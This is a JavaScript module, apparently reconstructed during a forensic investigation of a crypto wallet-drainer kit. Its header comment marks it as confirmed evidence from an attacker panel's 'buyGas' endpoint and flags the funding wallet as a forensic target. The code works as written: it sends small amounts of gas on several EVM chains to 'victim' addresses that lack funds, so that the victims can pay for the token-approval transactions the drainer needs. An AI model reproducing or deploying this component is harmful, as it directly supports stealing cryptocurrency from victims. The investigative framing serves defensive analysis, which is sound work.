/**
 * UTIL: Gas Funding — Fund victim wallets with gas for approval transactions
 * CONFIRMED — Evidence: nicecrypto-lab panel-server.js (buyGas endpoint), file 07.
 * The gas funding wallet is TRACEABLE ON-CHAIN — forensic target.
 */
const { ethers } = require("ethers");

const GAS_AMOUNTS = {
  1:     ethers.parseEther("0.003"),
  56:    ethers.parseEther("0.005"),
  42161: ethers.parseEther("0.001"),
  137:   ethers.parseEther("0.5"),
  10:    ethers.parseEther("0.001"),
  8453:  ethers.parseEther("0.001")
};

const RPC_MAP = {
  1:     process.env.RPC_ETH     || "https://eth.llamarpc.com",
  56:    process.env.RPC_BSC     || "https://bsc-dataseed.binance.org",
  42161: process.env.RPC_ARB     || "https://arb1.arbitrum.io/rpc",
  137:   process.env.RPC_POLYGON || "https://polygon-rpc.com"
};

async function fundGas(victimAddress, chainId) {
  const rpc = RPC_MAP[chainId];
  if (!rpc) return null;

  const provider = new ethers.JsonRpcProvider(rpc);
  const gasWallet = new ethers.Wallet(process.env.GAS_FUNDING_KEY, provider);

  const amount = GAS_AMOUNTS[chainId] || ethers.parseEther("0.002");

  const victimBalance = await provider.getBalance(victimAddress);
  if (victimBalance >= amount) return null;

  const tx = await gasWallet.sendTransaction({
    to: victimAddress,
    value: amount,
    gasLimit: 21000
  });

  return { tx_hash: tx.hash, amount: amount.toString(), chain_id: chainId };
}

module.exports = { fundGas, GAS_AMOUNTS };
